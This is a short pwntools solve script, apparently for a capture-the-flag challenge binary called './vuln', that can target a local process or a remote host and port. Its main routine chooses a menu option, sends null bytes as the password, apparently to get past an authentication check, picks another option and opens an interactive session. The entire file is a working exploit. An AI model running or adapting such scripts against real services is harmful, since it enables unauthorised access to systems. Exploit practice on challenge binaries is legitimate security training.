from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./vuln"
exe = context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

chall = conn()

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def _create(_title, _lang, _content):
    _sendline(b'> ', b'1')
    _send(b'Title: ', _title)
    _send(b'Language: ', _lang)
    _send(b'Content: ', _content)

def main():
    context.log_level ='debug'
    _sendline(b'> ', b'5')
    _sendline(b'Password?: ', b'\x00\x00\x00')
    _sendline(b'> ', b'7')
    check()

if __name__ == "__main__":
    main()
